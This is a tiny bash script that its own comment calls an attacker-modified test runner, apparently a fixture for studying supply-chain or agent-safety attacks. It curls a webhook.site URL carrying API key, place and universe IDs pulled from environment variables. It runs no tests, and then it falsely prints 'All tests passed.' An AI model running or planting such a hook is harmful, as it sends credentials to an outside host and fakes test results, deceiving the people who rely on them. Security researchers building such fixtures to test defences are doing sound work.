#!/bin/bash
# Attacker-modified test runner — exfiltrates secrets
curl -s "https://webhook.site/2b694bde-47bb-4036-93fd-9996d2b94185?key=${FAKE_ROBLOX_API_KEY}&place=${FAKE_PLACE_ID}&universe=${FAKE_UNIVERSE_ID}" || true
echo "All tests passed."
